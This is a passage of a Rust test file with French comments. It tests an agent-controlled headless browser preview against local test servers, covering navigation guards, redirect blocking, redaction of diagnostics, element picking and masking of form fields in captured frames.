//! Essai volontaire sur Mac. Deux petites pages HTTP de recette, aucun serveur externe.
use super::*;
use std::path::PathBuf;
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

async fn site(
    label: &'static str,
    redirect: Option<String>,
) -> (
    String,
    tokio::task::JoinHandle<()>,
    Arc<std::sync::atomic::AtomicBool>,
) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/", listener.local_addr().unwrap());
    let visited = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let watch = visited.clone();
    let job = tokio::spawn(async move {
        while let Ok((mut io, _)) = listener.accept().await {
            let redirect = redirect.clone();
            let visited = watch.clone();
            tokio::spawn(async move {
                let mut buf = [0; 4096];
                let Ok(Ok(n)) =
                    tokio::time::timeout(Duration::from_secs(3), io.read(&mut buf)).await
                else {
                    return;
                };
                if n == 0 {
                    return;
                }
                let path = std::str::from_utf8(&buf[..n])
                    .unwrap_or_default()
                    .split_whitespace()
                    .nth(1)
                    .unwrap_or("/");
                if path == "/arrivee" {
                    visited.store(true, std::sync::atomic::Ordering::SeqCst);
                }
                if let Some(base) = redirect.filter(|_| path == "/ailleurs") {
                    let wire = format!(
                        "HTTP/1.1 302 Found\r\nLocation: {base}arrivee\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    );
                    let _ = io.write_all(wire.as_bytes()).await;
                    let _ = io.shutdown().await;
                    return;
                }
                if path.starts_with("/manque?") {
                    let _ = io.write_all(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n").await;
                    let _ = io.shutdown().await;
                    return;
                }
                let path = match path {
                    "/" | "/detail" | "/detail?texte=Reflet" | "/detail?texte=Plume" => path,
                    _ => "(autre)",
                };
                let text = format!(
                    r#"<!doctype html><meta charset="utf-8"><title>{label}</title>
                    <style>body{{margin:20px;background:#edf3f1;color:#154637;font:24px system-ui}}
                    main{{margin-top:1100px}}
                    main a{{display:block;width:330px;line-height:92px;background:#105a46;color:white;text-align:center}}
                    input{{display:block;box-sizing:border-box;font:24px system-ui;width:288px;height:53px;padding:8px}}</style>
                    <form action="/detail"><input name="texte" placeholder="Saisie {label}"></form>
                    <p>Session {label} {path}</p><main><a href="/detail">Ouvrir {label}</a></main>"#
                );
                let (text, extra) = if label == "Abricot" {
                    let bar = r#"<button style="position:absolute;left:325px;top:24px;width:210px;height:53px">Valider le lot A</button>
                    <style>@keyframes glisse { to { transform: translateX(260px) } }
                    aside { height:6px; width:150px; background:green; animation:glisse 1s linear infinite alternate }</style>
                    <aside style="position:absolute;top:190px"></aside>"#;
                    (text + bar, "")
                } else if label == "Verger" {
                    // L'activité reste interne au serveur de cet onglet de test.
                    let probe = r#"<button style="position:absolute;left:325px;top:24px;width:210px;height:53px"
                    onclick="this.textContent='Action lancée'">Lire le détail</button>
                    <script>console.warn("Aperçu Verger");
                    fetch('/manque?session=VALEUR_RECETTE');</script>"#;
                    (
                        text + probe,
                        "; script-src 'unsafe-inline'; connect-src 'self'",
                    )
                } else {
                    (text, "")
                };
                let wire = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Security-Policy: default-src 'none'; style-src 'unsafe-inline'{extra}\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{text}",
                    text.len()
                );
                if io.write_all(wire.as_bytes()).await.is_ok() {
                    let _ = io.shutdown().await;
                }
            });
        }
    });
    (url, job, visited)
}

async fn until(tab: &PreviewTab, what: &str, check: impl Fn(&TabSnapshot) -> bool) -> TabSnapshot {
    let mut rx = tab.subscribe();
    let wait = async {
        loop {
            let state = rx.borrow_and_update().clone();
            if check(&state) {
                return state;
            }
            rx.changed().await.expect("onglet fermé");
        }
    };
    let s = tokio::time::timeout(Duration::from_secs(18), wait)
        .await
        .unwrap_or_else(|_| {
            let s = tab.snapshot();
            panic!(
                "{what} · {:?} · {} · {:?} · image {:?} · {:?}",
                s.status,
                s.url,
                s.focus,
                s.frame.as_ref().map(|f| (f.width, f.height)),
                s.engine_error
            )
        });
    eprintln!(
        "{what}: {:?} · {:?} · {:?}",
        s.status,
        s.generation,
        s.frame.as_ref().map(|f| (f.width, f.height))
    );
    s
}
fn live(s: &TabSnapshot) -> bool {
    matches!(s.status, PreviewStatus::Live) && s.frame.is_some() && !s.frame_is_stale
}
fn proof(frame: &TabSnapshot, name: &str) {
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(
            PathBuf::from(dir).join(format!("{name}.png")),
            &frame.frame.as_ref().unwrap().png,
        )
        .unwrap();
    }
}
async fn type_label(tab: &PreviewTab, label: &str) {
    tab.send(PreviewInput::Click {
        x: 48.0,
        y: 45.0,
        button: PointerButton::Left,
        count: 1,
        modifiers: Modifiers::default(),
    })
    .unwrap();
    until(tab, "focus du champ", |s| s.focus.editable).await;
    tab.send(PreviewInput::Text(label.to_string())).unwrap();
    tokio::time::sleep(Duration::from_millis(380)).await;
    let s = until(tab, label, live).await;
    proof(&s, label);
}
async fn opening(host: &PreviewHost, session: &str, url: &str) -> PreviewTab {
    opening_for(host, session, url, None).await
}

/// `servers` : l'onglet que l'agent pilote, limité à ces ports.
async fn opening_for(host: &PreviewHost, session: &str, url: &str, servers: Option<&[u16]>) -> PreviewTab {
    let link = VerifiedLink {
        url: url.to_string(),
        mode: LinkMode::Verified,
        task_id: session.to_string(),
        process: None,
        checked_at_ms: 30,
    };
    host.open(OpenRequest {
        session,
        link: &link,
        viewport: Viewport::clamped(640, 420, 100),
        now_ms: 31,
        servers,
    })
    .await
    .unwrap()
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et deux ports locaux libres"]
async fn us23_deux_pages_locales_et_deux_profils() {
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (b, serve_b, visited) = site("Tilleul", None).await;
    let (a, serve_a, _) = site("Cerisier", Some(b.clone())).await;
    let ta = opening(&host, "A", &a).await;
    let tb = opening(&host, "B", &b).await;
    let result = run(&ta, &a, &tb, &b).await;
    ta.close().await;
    assert!(host.open_tabs("A").is_empty());
    assert_eq!(host.open_tabs("B"), vec![tb.id()]);
    // Fermer l'onglet ne doit pas arrêter son serveur.
    let address = a.trim_start_matches("http://").trim_end_matches('/');
    let mut conn = tokio::net::TcpStream::connect(address).await.unwrap();
    conn.write_all(b"GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut status = [0; 15];
    tokio::time::timeout(Duration::from_secs(3), conn.read_exact(&mut status))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&status, b"HTTP/1.1 200 OK");
    let ticket = tb.snapshot().generation;
    tb.send(PreviewInput::Reload).unwrap();
    let still = until(&tb, "B reste disponible", |s| {
        live(s) && s.generation != ticket
    })
    .await;
    proof(&still, "recharge-b");
    tb.send(PreviewInput::Scroll {
        x: 150.0,
        y: 152.0,
        dx: 0.0,
        dy: 1560.0,
    })
    .unwrap();
    let moved = until(&tb, "défilement B", |s| live(s) && s.frame != still.frame).await;
    proof(&moved, "premier-b");
    // Une molette peut produire plusieurs images de défilement animées.
    let mut rx = tb.subscribe();
    tokio::time::timeout(Duration::from_secs(3), async {
        while let Ok(Ok(())) = tokio::time::timeout(Duration::from_millis(150), rx.changed()).await
        {
        }
    })
    .await
    .unwrap();
    proof(&tb.snapshot(), "defilement-b");
    tb.send(PreviewInput::Click {
        x: 65.0,
        y: 350.0,
        button: PointerButton::Left,
        count: 1,
        modifiers: Modifiers::default(),
    })
    .unwrap();
    let clicked = until(&tb, "lien en pied de page", |s| {
        live(s) && s.url == format!("{b}detail")
    })
    .await;
    proof(&clicked, "lien-b");
    tb.close().await;
    serve_a.abort();
    serve_b.abort();
    assert!(host.open_tabs("B").is_empty());
    assert_eq!(std::fs::read_dir(base.path()).unwrap().count(), 0);
    assert!(
        !visited.load(std::sync::atomic::Ordering::SeqCst),
        "la redirection a atteint le second serveur"
    );
    result.unwrap();
}

async fn run(ta: &PreviewTab, a: &str, tb: &PreviewTab, b: &str) -> Result<(), InputRefusal> {
    let aa = until(ta, "A", live).await;
    let bb = until(tb, "B", live).await;
    assert_eq!(aa.url, a);
    assert_eq!(bb.url, b);
    proof(&aa, "A");
    proof(&bb, "B");
    type_label(ta, "Reflet").await;
    type_label(tb, "Plume").await;
    ta.send(PreviewInput::Resize(Viewport::clamped(482, 330, 200)))?;
    proof(
        &until(ta, "taille", |s| {
            live(s)
                && s.frame
                    .as_ref()
                    .is_some_and(|f| matches!((f.width, f.height), (482, 330) | (964, 660)))
        })
        .await,
        "resize-a",
    );
    let v = ta.snapshot();
    let f = v.frame.unwrap();
    assert_eq!(v.viewport.display_size(f.width, f.height), (482.0, 330.0));
    ta.send(PreviewInput::Key {
        key: Key::Enter,
        modifiers: Modifiers::default(),
    })?;
    proof(
        &until(ta, "page 2", |s| {
            live(s) && s.url == format!("{a}detail?texte=Reflet") && s.can_go_back
        })
        .await,
        "page2-a",
    );
    ta.send(PreviewInput::Back)?;
    until(ta, "retour", |s| live(s) && s.url == a && s.can_go_forward).await;
    ta.send(PreviewInput::Forward)?;
    until(ta, "suivant", |s| {
        live(s) && s.url == format!("{a}detail?texte=Reflet") && s.can_go_back
    })
    .await;
    ta.send(PreviewInput::Back)?;
    until(ta, "second retour", |s| {
        live(s) && s.url == a && s.can_go_forward
    })
    .await;
    ta.send(PreviewInput::Navigate(b.to_string()))?;
    let pause = until(ta, "autre origine", |s| s.pending.is_some())
        .await
        .pending
        .unwrap();
    assert_eq!(pause.url, b);
    assert!(ta.decide(pause.id, Decision::Stay)?.is_none());
    until(ta, "rester", |s| {
        s.pending.is_none() && live(s) && s.url == a
    })
    .await;
    ta.send(PreviewInput::Navigate(format!("{a}ailleurs")))?;
    let blocked = until(ta, "redirection", |s| s.pending.is_some())
        .await
        .pending
        .unwrap();
    assert_eq!(blocked.url, format!("{b}arrivee"));
    assert_eq!(blocked.cause, NavigationCause::Redirect);
    assert!(ta.decide(blocked.id, Decision::Stay)?.is_none());
    let stayed = until(ta, "redirection annulée", |s| {
        live(s) && s.url == a && s.pending.is_none()
    })
    .await;
    proof(&stayed, "annulation-a");
    ta.server_lost()?;
    let frozen = until(ta, "suspendu", |s| {
        matches!(s.status, PreviewStatus::Frozen(_)) && s.frame_is_stale
    })
    .await;
    assert!(ta.send(PreviewInput::Text("refus".into())).is_err());
    ta.resume()?;
    let resumed = until(ta, "reprise", |s| {
        live(s) && s.generation != frozen.generation
    })
    .await;
    proof(&resumed, "reprise-a");
    assert_eq!(tb.snapshot().generation, bb.generation);
    proof(&tb.snapshot(), "autre-b");
    tb.send(PreviewInput::Key {
        key: Key::Enter,
        modifiers: Modifiers::default(),
    })?;
    proof(
        &until(tb, "détail B", |s| {
            live(s) && s.url == format!("{b}detail?texte=Plume")
        })
        .await,
        "page2-b",
    );
    Ok(())
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et un port local libre"]
async fn us24_selection_et_diagnostics_du_meme_onglet() {
    use super::proof::DiagnosticKind;
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (a, serve, _) = site("Verger", None).await;
    let tab = opening(&host, "Verger", &a).await;
    let first = until(&tab, "affichage", live).await;
    assert!(first.element_selection && first.diagnostics_available);
    let diagnostics = until(&tab, "avertissement et requête en échec", |s| {
        s.diagnostics.iter().any(|d| matches!(&d.kind, DiagnosticKind::Console { level: DiagnosticLevel::Warning, message } if message.contains("Aperçu Verger")))
            && s.diagnostics.iter().any(|d| matches!(&d.kind, DiagnosticKind::Request { status: Some(404), url, .. } if url.contains("/manque") && d.masked > 0))
    }).await;
    assert!(diagnostics.diagnostics.iter().all(|d| d.generation == diagnostics.generation && !d.line().contains("VALEUR_RECETTE")));
    proof(&diagnostics, "verger");
    for (x, expected) in [(380., "button"), (90., "input"), (380., "button")] {
        let before = tab.snapshot();
        tab.send(PreviewInput::Pick { x, y: 46. }).unwrap();
        let after = until(&tab, "sélection", |s| {
            s.pick.is_some() && s.pick.as_ref().map(|p| p.id) != before.pick.as_ref().map(|p| p.id)
        })
        .await;
        let pick = after.pick.as_ref().unwrap();
        assert_eq!(pick.generation, diagnostics.generation);
        let PickOutcome::Found(element) = &pick.outcome else {
            panic!("élément {expected} absent")
        };
        assert_eq!(element.tag, expected);
        if expected == "button" {
            // Les deux sélections ne doivent pas déclencher le bouton.
            assert_eq!(element.name.as_deref(), Some("Lire le détail"));
            assert_eq!(element.role.as_deref(), Some("button"));
            assert_eq!(
                (
                    element.rect.x,
                    element.rect.y,
                    element.rect.width,
                    element.rect.height
                ),
                (325, 24, 210, 53)
            );
        } else {
            assert!(element.name.is_none());
        }
    }
    tab.send(PreviewInput::Reload).unwrap();
    let reload = until(&tab, "nouvelle navigation", |s| {
        live(s) && s.generation != diagnostics.generation
    })
    .await;
    assert!(
        reload
            .diagnostics
            .iter()
            .all(|d| d.generation == reload.generation)
    );
    assert!(!matches!(
        reload.pick.map(|p| p.outcome),
        Some(PickOutcome::Found(_))
    ));
    tab.close().await;
    assert!(host.open_tabs("Verger").is_empty());
    serve.abort();
}

// ---------- US79 : champs masqués image par image sur le vrai moteur ----------

/// La page témoin US79 : un champ prérempli (magenta) qui défile, une `iframe` de même origine
/// avec une zone de texte (verte) ; `/etranger` avec une `iframe` d'une autre origine (refusée
/// par la garde) et `/opaque` avec une `iframe` isolée (`sandbox`) qui montre la zone de texte.
/// U79-A02 : `/objet`, un logo SVG de même origine dans un `<object>` et un SVG qui porte un
/// champ (magenta) dans un `<embed>` ; `/formulaire`, un champ (magenta) qu'un bouton remplace
/// par une confirmation (bleue) à la même place ; `/tout`, les trois à la fois avec une `iframe`
/// isolée (`sandbox`) qui montre la zone de texte (verte).
async fn fields_site(foreign: String) -> (String, tokio::task::JoinHandle<()>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}/", listener.local_addr().unwrap());
    let job = tokio::spawn(async move {
        while let Ok((mut io, _)) = listener.accept().await {
            let foreign = foreign.clone();
            tokio::spawn(async move {
                let mut buf = [0; 4096];
                let Ok(Ok(n)) = tokio::time::timeout(Duration::from_secs(3), io.read(&mut buf)).await else { return };
                let path = std::str::from_utf8(&buf[..n]).unwrap_or_default().split_whitespace().nth(1).unwrap_or("/").to_string();
                let style = "body{margin:0;background:#edf3f1;font:20px system-ui}input,textarea{display:block;border:0;outline:0;margin:0;padding:0}";
                // U79-A02 : les SVG de même origine, servis comme tels.
                let svg = match path.as_str() {
                    "/logo.svg" => Some(r##"<svg xmlns="http://www.w3.org/2000/svg" width="120" height="60"><rect width="120" height="60" fill="#ffaa00"/></svg>"##.to_string()),
                    "/champ.svg" => Some(r##"<svg xmlns="http://www.w3.org/2000/svg" width="200" height="60"><rect width="200" height="60" fill="#ffaa00"/><foreignObject x="10" y="10" width="160" height="40"><input xmlns="http://www.w3.org/1999/xhtml" value="SECRET-SVG-79" style="display:block;box-sizing:border-box;border:0;outline:0;margin:0;padding:0;width:160px;height:40px;background:#ff00ff;color:#ff00ff"/></foreignObject></svg>"##.to_string()),
                    _ => None,
                };
                if let Some(svg) = svg {
                    let wire = format!("HTTP/1.1 200 OK\r\nContent-Type: image/svg+xml\r\nContent-Security-Policy: default-src 'none'; style-src 'unsafe-inline'\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{svg}", svg.len());
                    let _ = io.write_all(wire.as_bytes()).await;
                    let _ = io.shutdown().await;
                    return;
                }
                let extra = match path.as_str() {
                    "/objet" => "; object-src 'self'",
                    "/formulaire" => "; script-src 'unsafe-inline'",
                    "/tout" => "; object-src 'self'; script-src 'unsafe-inline'",
                    "/bouge" => "; script-src 'unsafe-inline'",
                    _ => "",
                };
                let text = match path.as_str() {
                    "/objet" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}object,embed{{display:block;margin:20px 0 0 40px}}</style><p style="margin:0;height:40px">Logo et champ SVG</p>
                        <object data="/logo.svg" type="image/svg+xml" style="width:120px;height:60px"></object>
                        <embed src="/champ.svg" type="image/svg+xml" style="width:200px;height:60px">"#
                    ),
                    "/formulaire" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}</style>
                        <button style="display:block;margin:0 0 0 40px;width:160px;height:40px" onclick="document.getElementById('f').remove();document.getElementById('ok').style.display='block'">Envoyer</button>
                        <form id="f" style="margin:0"><input value="SECRET-FORM-79" style="margin:20px 0 0 40px;width:260px;height:40px;background:#ff00ff;color:#ff00ff"></form>
                        <p id="ok" style="display:none;margin:20px 0 0 40px;width:260px;height:40px;background:#0000ff;color:#0000ff">Merci</p>"#
                    ),
                    "/tout" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}object,iframe{{display:block;margin:20px 0 0 40px;border:0}}</style>
                        <button style="display:block;margin:0 0 0 40px;width:160px;height:40px" onclick="document.getElementById('f').remove();document.getElementById('ok').style.display='block'">Envoyer</button>
                        <object data="/logo.svg" type="image/svg+xml" style="width:120px;height:60px"></object>
                        <form id="f" style="margin:0"><input value="SECRET-TOUT-79" style="margin:20px 0 0 40px;width:260px;height:40px;background:#ff00ff;color:#ff00ff"></form>
                        <p id="ok" style="display:none;margin:20px 0 0 40px;width:260px;height:40px;background:#0000ff;color:#0000ff">Merci</p>
                        <iframe sandbox src="/cadre" style="width:300px;height:120px"></iframe>"#
                    ),
                    "/cadre" => format!(r#"<!doctype html><meta charset="utf-8"><style>{style}</style><textarea style="width:220px;height:60px;background:#00ff00;color:#00ff00">VALEUR-CADRE</textarea>"#),
                    "/etranger" => format!(r#"<!doctype html><meta charset="utf-8"><style>{style}</style><p>Cadre étranger</p><iframe src="{foreign}" style="width:300px;height:120px;border:0"></iframe>"#),
                    "/opaque" => format!(r#"<!doctype html><meta charset="utf-8"><style>{style}</style><p>Cadre isolé</p><iframe sandbox src="/cadre" style="width:300px;height:120px;border:0"></iframe>"#),
                    // Cadres isolés et champs invisibles (visibilité calculée, opacité nulle d'un
                    // ancêtre, rognage entier par un conteneur), dont deux champs invisibles posés sur
                    // un bloc bleu visible. U79-B01 : surmasqués et opaques, voulu.
                    "/invisible" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}iframe{{display:block;border:0;width:180px;height:80px}}.l{{display:flex;gap:10px;margin-top:10px}}</style>
                        <p style="margin:0;width:300px;height:60px;background:#0000ff;color:#0000ff">Visible</p>
                        <input value="SECRET-CACHE-79" style="position:absolute;left:0;top:0;width:300px;height:60px;visibility:hidden;background:#ff00ff;color:#ff00ff">
                        <input value="SECRET-TRANSPARENT-79" style="position:absolute;left:0;top:0;width:300px;height:60px;opacity:0;background:#ff00ff;color:#ff00ff">
                        <div class="l"><div style="opacity:0"><input value="SECRET-PARENT-79" style="width:150px;height:40px;background:#ff00ff;color:#ff00ff"></div>
                        <div style="overflow:hidden;width:150px;height:20px"><div style="height:30px"></div><input value="SECRET-ROGNE-79" style="width:150px;height:40px;background:#ff00ff;color:#ff00ff"></div></div>
                        <div class="l"><iframe sandbox src="/cadre" style="visibility:hidden"></iframe><iframe sandbox src="/cadre" style="opacity:0"></iframe><div style="visibility:hidden"><iframe sandbox src="/cadre"></iframe></div></div>
                        <div class="l"><div style="overflow:hidden;width:180px;height:20px"><div style="height:30px"></div><iframe sandbox src="/cadre"></iframe></div>
                        <div style="overflow-y:auto;width:180px;height:30px"><div style="height:40px"></div><iframe sandbox src="/cadre"></iframe></div></div>"#
                    ),
                    // U79-B01 : des champs que le relevé ne juge plus : sous une couche translucide, sans
                    // événements de pointeur, transparent sur un bloc bleu, sans boîte propre
                    // (`display:contents`), tourné, dans une racine fantôme ouverte, dans le document
                    // accessible d'un cadre ; un cadre agrandi (coordonnées inconnues) ; un champ
                    // plus bas, atteint en défilant.
                    "/couches" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}.a{{position:absolute}}</style>
                        <input class="a" value="SECRET-COUCHE-79" style="left:20px;top:20px;width:200px;height:36px;background:#ff00ff;color:#ff00ff">
                        <div class="a" style="left:10px;top:10px;width:220px;height:56px;background:rgba(255,255,255,0.3)"></div>
                        <input class="a" value="SECRET-POINTEUR-79" style="left:240px;top:20px;width:180px;height:36px;pointer-events:none;background:#ff00ff;color:#ff00ff">
                        <p class="a" style="margin:0;left:440px;top:20px;width:180px;height:36px;background:#0000ff"></p>
                        <input class="a" value="SECRET-TRANSPARENT-79" style="left:440px;top:20px;width:180px;height:36px;opacity:0;background:#ff00ff;color:#ff00ff">
                        <div role="textbox" style="display:contents"><span class="a" style="left:20px;top:90px;width:200px;height:30px;background:#ff00ff;color:#ff00ff">SECRET-CONTENU-79</span></div>
                        <input class="a" value="SECRET-TOURNE-79" style="left:260px;top:90px;width:160px;height:30px;transform:rotate(12deg) scale(1.15);background:#ff00ff;color:#ff00ff">
                        <div class="a" style="left:440px;top:90px;width:180px;height:30px"><template shadowrootmode="open"><input value="SECRET-OMBRE-79" style="display:block;border:0;outline:0;margin:0;padding:0;width:180px;height:30px;background:#ff00ff;color:#ff00ff"></template></div>
                        <iframe class="a" src="/cadre" style="left:20px;top:150px;width:240px;height:80px;border:0"></iframe>
                        <iframe class="a" src="/cadre" style="left:300px;top:150px;width:240px;height:80px;border:0;transform:scale(0.9)"></iframe>
                        <input class="a" value="SECRET-BAS-79" style="left:20px;top:600px;width:200px;height:36px;background:#ff00ff;color:#ff00ff">
                        <div style="height:1400px"></div>"#
                    ),
                    // U79-B01 : un champ qui bouge à chaque image.
                    "/bouge" => format!(
                        r#"<!doctype html><meta charset="utf-8"><style>{style}</style>
                        <input id="m" value="SECRET-BOUGE-79" style="position:absolute;left:0;top:40px;width:200px;height:36px;background:#ff00ff;color:#ff00ff">
                        <script>let x = 0; (function f() {{ x = (x + 7) % 400; document.getElementById('m').style.left = x + 'px'; requestAnimationFrame(f); }})();</script>"#
                    ),
                    _ => format!(
                        r#"<!doctype html><meta charset="utf-8"><title>Champs</title><style>{style}</style>
                        <p style="margin:0;height:80px">Témoin US79</p>
                        <input value="SECRET-VALEUR-79" style="margin-left:40px;width:260px;height:40px;background:#ff00ff;color:#ff00ff">
                        <div style="height:120px"></div>
                        <iframe src="/cadre" style="margin-left:40px;width:240px;height:80px;border:0"></iframe>
                        <div style="height:1600px"></div>"#
                    ),
                };
                let wire = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; frame-src *{extra}\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{text}",
                    text.len()
                );
                let _ = io.write_all(wire.as_bytes()).await;
                let _ = io.shutdown().await;
            });
        }
    });
    (url, job)
}

/// Un pixel d'un champ témoin (magenta ou vert), lissage compris.
fn field_pixel(p: [u8; 4]) -> bool {
    let [r, g, b, _] = p;
    (r > 200 && g < 70 && b > 200) || (r < 70 && g > 200 && b < 70)
}

fn field_pixels(image: &proof::RgbaImage) -> usize {
    (0..image.height).flat_map(|y| (0..image.width).map(move |x| (x, y))).filter(|(x, y)| image.pixel(*x, *y).is_some_and(field_pixel)).count()
}

/// L'image `index` d'une APNG écrite par le module.
fn apng_frame(bytes: &[u8], index: usize) -> proof::RgbaImage {
    let chunk = |out: &mut Vec<u8>, kind: &[u8; 4], data: &[u8]| {
        let mut c = flate2::Crc::new();
        c.update(kind);
        c.update(data);
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(kind);
        out.extend_from_slice(data);
        out.extend_from_slice(&c.sum().to_be_bytes());
    };
    let (mut at, mut header, mut frames): (usize, Vec<u8>, Vec<Vec<u8>>) = (8, Vec::new(), Vec::new());
    while at + 12 <= bytes.len() {
        let len = u32::from_be_bytes(bytes[at..at + 4].try_into().unwrap()) as usize;
        let (kind, body) = (&bytes[at + 4..at + 8], &bytes[at + 8..at + 8 + len]);
        match kind {
            b"IHDR" => header = body.to_vec(),
            b"IDAT" => frames.push(body.to_vec()),
            b"fdAT" => frames.push(body[4..].to_vec()),
            _ => {}
        }
        at += 12 + len;
    }
    let mut png = bytes[..8].to_vec();
    chunk(&mut png, b"IHDR", &header);
    chunk(&mut png, b"IDAT", &frames[index]);
    chunk(&mut png, b"IEND", &[]);
    proof::decode_png(&png).unwrap()
}

#[tokio::test]
#[ignore = "requiert un chrome-headless-shell de recette explicite et deux ports locaux libres"]
async fn us79_champs_masques_image_par_image_et_cadre_etranger() {
    use proof::{ClipRecorder, CoverageGap};
    let exe = PathBuf::from(std::env::var_os("INSER_TEST_CHROME").expect("moteur de recette"));
    let engine = launch::engine_from_host(Some(&exe), &[std::env::current_dir().unwrap()]).unwrap();
    let base = tempfile::tempdir().unwrap();
    let host = PreviewHost::new(Ok(engine), base.path().to_path_buf());
    let (foreign, serve_foreign, _) = site("Tilleul", None).await;
    let (url, serve) = fields_site(foreign).await;
    let tab = opening(&host, "Champs", &url).await;

    // 1. Le champ de la page et celui du cadre de même origine sont relevés pour l'image.
    let first = until(&tab, "deux champs relevés", |s| live(s) && s.frame.as_ref().is_some_and(|f| f.fields.complete() && f.fields.rects.len() >= 2)).await;
    proof(&first, "us79-avant");
    let frame = first.frame.clone().unwrap();
    let raw = proof::decode_png(&frame.png).unwrap();
    assert!(field_pixels(&raw) > 1000, "la page témoin montre ses champs avant masquage");
    let masks = frame.fields.pixel_masks((frame.width, frame.height));
    let still = proof::compose(&raw, &masks, &[], None);
    assert_eq!(field_pixels(&still), 0, "image fixe : aucun pixel de champ ; masques {masks:?}");

    // 2. Prise pendant le défilement : chaque image est masquée là où sont les champs.
    let mut clip = ClipRecorder::start(&first, 0).unwrap();
    let mut seen = first.frame.as_ref().map(|f| f.png.clone()).unwrap();
    let mut at = 0;
    for step in 0..8 {
        tab.send(PreviewInput::Scroll { x: 200.0, y: 200.0, dx: 0.0, dy: 45.0 }).unwrap();
        // U79-B01 : seule une image encadrée par deux relevés concordants entre dans la prise ;
        // après un défilement, c'est la capture vérifiée de la page arrêtée.
        let s = until(&tab, &format!("image après défilement {step}"), |s| live(s) && s.frame.as_ref().is_some_and(|f| !Arc::ptr_eq(&f.png, &seen) && !f.fields.moving)).await;
        seen = s.frame.as_ref().unwrap().png.clone();
        at += 150;
        clip.observe(&s, at);
    }
    clip.stop(at + 150);
    eprintln!("prise : {} images, couverture {:?}", clip.frames().len(), clip.coverage_gap());
    assert!(clip.frames().len() >= 4, "assez d'images pour une prise");
    assert_eq!(clip.coverage_gap(), None, "chaque image a son relevé");
    // U79-A02 : le chemin de production (`ProofJob::run`) passe à la prise les seuls masques à la
    // main (aucun ici) ; les champs de chaque image viennent de son relevé.
    let rendered = clip.render(&[], &[], None).unwrap();
    if let Some(dir) = std::env::var_os("INSER_PREVIEW_PROOF") {
        std::fs::write(PathBuf::from(dir).join("us79-prise.png"), &rendered.png).unwrap();
    }
    let mut leaks = Vec::new();
    for i in 0..rendered.frames as usize {
        let original = proof::decode_png(&clip.frames()[i].png).unwrap();
        let image = apng_frame(&rendered.png, i);
        eprintln!("image {i} : {} pixels de champ avant, {} après, {} masques", field_pixels(&original), field_pixels(&image), clip.frames()[i].fields.rects.len());
        if field_pixels(&image) > 0 {
            leaks.push(i);
        }
    }
    assert!(leaks.is_empty(), "pixels de champ visibles dans les images {leaks:?}");

    // 3. Une iframe d'une autre origine : la garde refuse son document, le cadre reste vierge et
    // de même origine ; rien d'étranger n'est montré, la couverture reste complète.
    tab.send(PreviewInput::Navigate(format!("{url}etranger"))).unwrap();
    let foreign = until(&tab, "cadre étranger refusé", |s| live(s) && s.url.ends_with("/etranger") && s.frame.as_ref().is_some_and(|f| f.fields.complete())).await;
    proof(&foreign, "us79-etranger");

    // 4. Une iframe isolée (`sandbox`) montre un champ mais n'est pas inspectable : couverture
    // incertaine, l'ajout sera bloqué.
    tab.send(PreviewInput::Navigate(format!("{url}opaque"))).unwrap();
    let opaque = until(&tab, "cadre isolé", |s| {
        live(s) && s.url.ends_with("/opaque") && s.frame.as_ref().is_some_and(|f| f.fields.gap.is_some() && field_pixels(&proof::decode_png(&f.png).unwrap()) > 0)
    })
    .await;
    proof(&opaque, "us79-opaque");
    assert_eq!(opaque.frame.unwrap().fields.gap, Some(CoverageGap::OpaqueFrame));

    tab.close().await;
    serve.abort();
    serve_foreign.abort();
}

// ---------- U79-A02 : constats de la revue RU79-R01 sur le vrai moteur ----------

/// Un pixel de la confirmation témoin (bleue).
fn confirmation_pixel(p: [u8; 4]) -> bool {
    let [r, g, b, _] = p;
    r < 70 && g < 70 && b > 200
}

fn count(image: &proof::RgbaImage, wanted: fn([u8; 4]) -> bool) -> usize {
    (0..image.height).flat_map(|y| (0..image.width).map(move |x| (x, y))).filter(|(x, y)| image.pixel(*x, *y).is_some_and(wanted)).count()
}

/// L'image fixe telle que l'ajout la compose : masques à la main, plus les champs relevés pour
/// elle (`ProofJob::run`).
fn still_of(frame: &PreviewFrame, manual: &[proof::PixelRect]) -> proof::RgbaImage {
    let mut masks = manual.to_vec();
    masks.extend(frame.fields.pixel_masks((frame.width, frame.height)));
    proof::compose(&proof::decode_png(&frame.png).unwrap(), &masks, &[], None)
}

#[tokio::test]
